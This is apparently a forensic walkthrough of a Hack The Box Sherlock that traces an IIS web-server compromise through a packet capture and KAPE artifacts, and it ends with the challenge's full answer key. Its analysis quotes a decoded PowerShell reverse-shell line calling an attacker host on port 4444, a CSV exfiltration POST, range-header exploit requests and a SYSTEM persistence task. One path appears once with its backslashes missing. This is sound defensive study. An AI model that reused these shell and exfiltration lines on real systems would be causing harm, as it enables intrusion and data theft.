# Hack The Box Sherlock - AfterHours

Difficulty: Easy  
Category: Digital Forensics / Network Traffic  
Archive password: hacktheblue

## Overview

The package contained a network capture and a KAPE collection from WEB-01. The investigation revealed two IIS attacks, a PowerShell reverse shell, database enumeration, CSV exfiltration, and scheduled-task persistence.

## Evidence extraction

I checked the archive before extracting it:

    unzip -l AfterHours.zip

The -l flag lists archive contents. The archive contained capture.pcapng and web01-kape.zip.

I extracted the evidence with:

    unzip -P hacktheblue -o AfterHours.zip
    unzip -P hacktheblue -o web01-kape.zip -d web01-kape

The -P flag supplies the password, -o overwrites existing files without prompting, and -d selects the destination directory.

## Establishing the order of events

I reviewed the IIS log:

    sed -n '1,240p' web01-kape/IISLogs/iis-w3c-window.log

The suspicious traffic came from two addresses:

    172.16.176.66
    172.16.176.207

The .66 activity occurred first, around 09:40 UTC. The .207 activity followed around 09:41 UTC.

To verify the order in the PCAP, I extracted HTTP request fields:

    tshark -r capture.pcapng \
      -Y 'http.request' \
      -T fields \
      -e frame.number \
      -e frame.time \
      -e ip.src \
      -e ip.dst \
      -e tcp.dstport \
      -e http.request.method \
      -e http.request.uri \
      -e http.host \
      -e http.user_agent

The -r flag reads the capture. The -Y flag applies a display filter. The -T fields option prints selected fields, and each -e option selects one field.

## Tasks 1 and 2 - first malicious requests

The earliest malicious source address was:

    172.16.176.66

The requests included:

    /WEB~1.CON
    /WEB~2.CON
    /web.config

They were followed by crafted range requests:

    Range: bytes=9101-,256-
    Range: bytes=9101-,512-
    Range: bytes=9101-,1024-

This pattern matches IIS2Bleed, an HTTP.sys information-disclosure vulnerability involving short names and crafted range requests.

The CVE was:

    CVE-2026-145705

## Task 3 - exposed configuration

I inspected the portal configuration:

    sed -n '1,220p' web01-kape/C/inetpub/wwwroot/SupplierPortal/web.config

It contained:

    <add key="DispatchExportRoot"
         value="C:ProgramDataRooklineDispatchExports" />

The full dispatch export directory was:

    C:ProgramDataRooklineDispatchExports

The same configuration exposed a connection string for the RooklineDispatch SQL Server database.

## Tasks 4 and 5 - later malicious requests

The later malicious source address was:

    172.16.176.207

The request used a very long path containing traversal segments, the cookieless token (X(A)), encoded Unicode quotation marks and line separators, and an ASP.NET WinSxS default.aspx target. The path was similar to:

    /.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_.../default.aspx

The request injected VB.NET code into the ASP.NET dynamic compilation process. This behavior matches NemesIIS.

The CVE was:

    CVE-2026-142748

## Tasks 6 and 7 - reverse shell

I listed the TCP streams:

    tshark -r capture.pcapng -Y 'tcp' -T fields \
      -e tcp.stream \
      -e ip.src \
      -e ip.dst \
      -e tcp.srcport \
      -e tcp.dstport | sort -n -u

The relevant streams were stream 16 for command delivery and stream 17 for the reverse shell.

I reconstructed stream 16:

    tshark -r capture.pcapng -qz follow,tcp,ascii,16

The -q flag suppresses normal packet output. The -z follow,tcp,ascii,16 option reconstructs TCP stream 16 as readable ASCII.

The X-C0 header contained an encoded PowerShell payload. The decoded command created a TCP client:

    $c=New-Object Net.Sockets.TcpClient('172.16.176.207',4444)
    $s=$c.GetStream()

The payload was executed by:

    powershell.exe

The reverse-shell destination port was:

    4444

I confirmed the shell traffic with:

    tshark -r capture.pcapng -qz follow,tcp,ascii,17

The first command returned:

    whoami
    iis apppool\supplierportal

This showed that the commands were running as the IIS application pool identity.

## Task 8 - database query

The attacker used the exposed SQL connection and ran a query equivalent to:

    $db=New-Object System.Data.SqlClient.SqlConnection(
      'Data Source=.\SQLEXPRESS;Initial Catalog=RooklineDispatch;Integrated Security=True')
    $db.Open()
    $q=$db.CreateCommand()
    $q.CommandText='SELECT COUNT(*) FROM dbo.Shipments'
    $q.ExecuteScalar()
    $db.Close()

The result was:

    120

Therefore, the query returned 120 shipment records.

## Task 9 - CSV exfiltration

The attacker enumerated the export directory:

    Get-ChildItem C:\ProgramData\Rookline\Dispatch\Exports -File |
      Select-Object Name,Length

The important file was:

    dispatch-manifest.csv    18133 bytes

The PCAP showed WEB-01 sending:

    POST /api/v1/dispatch HTTP/1.1
    Host: 172.16.176.207:8088
    Content-Type: text/csv
    Content-Length: 18133

The required URI path was:

    /api/v1/dispatch

The destination was 172.16.176.207 on TCP port 8088.

## Tasks 10 to 12 - modified script and persistence

The attacker modified:

    C:\ProgramData\Rookline\Dispatch\Jobs\manifest-health.ps1

The added code uploaded the manifest and, after receiving HTTP status 200, wrote a state file containing the manifest hash:

    $state=Join-Path $root "Reports\manifest-sync.state"
    if($r.StatusCode -eq 200){
        Set-Content -LiteralPath $state -Value $summary.manifestSha256 -Encoding ASCII
    }

The successful-transfer marker was:

    C:\ProgramData\Rookline\Dispatch\Reports\manifest-sync.state

I searched the Task Scheduler files:

    find web01-kape/C/Windows/System32/Tasks -type f

The suspicious task was:

    web01-kape/C/Windows/System32/Tasks/Rookline/Dispatch/Manifest Health

Its XML contained:

    <URI>\Rookline\Dispatch\Manifest Health</URI>

The task executed:

    powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\ProgramData\Rookline\Dispatch\Jobs\manifest-health.ps1

The principal used SID S-1-5-18, which is the built-in SYSTEM account.

The full Task Scheduler path was:

    \Rookline\Dispatch\Manifest Health

The task runs under:

    SYSTEM

## Timeline

| UTC | Event |
|---|---|
| 09:40:22 | 172.16.176.66 begins IIS2Bleed-style short-name and range requests. |
| 09:41:07 | 172.16.176.207 sends the NemesIIS code-injection request. |
| 09:41:09 | The PowerShell reverse-shell payload is delivered. |
| 09:41 onward | WEB-01 connects to 172.16.176.207:4444. |
| 09:46:19 | Reconnaissance and the shipment database query are executed. |
| 09:51:07 | WEB-01 posts the CSV to 172.16.176.207:8088/api/v1/dispatch. |
| After transfer | The modified scheduled task records the transfer state. |

## Final answers

| Task | Answer |
|---:|---|
| 1 | 172.16.176.66 |
| 2 | CVE-2026-145705 |
| 3 | C:\ProgramData\Rookline\Dispatch\Exports |
| 4 | 172.16.176.207 |
| 5 | CVE-2026-142748 |
| 6 | powershell.exe |
| 7 | 4444 |
| 8 | 120 |
| 9 | /api/v1/dispatch |
| 10 | \Rookline\Dispatch\Manifest Health |
| 11 | SYSTEM |
| 12 | C:\ProgramData\Rookline\Dispatch\Reports\manifest-sync.state |

## Conclusion

The incident began with an IIS2Bleed attempt from 172.16.176.66. The later NemesIIS exploit from 172.16.176.207 achieved command execution as IIS APPPOOL\SupplierPortal. The attacker opened a PowerShell reverse shell on port 4444, queried 120 shipment records, and exfiltrated dispatch-manifest.csv to /api/v1/dispatch on port 8088.

Persistence was achieved by modifying a PowerShell maintenance script executed by the \Rookline\Dispatch\Manifest Health scheduled task under SYSTEM. The modified script uploaded the dispatch manifest and recorded successful transfers in manifest-sync.state.
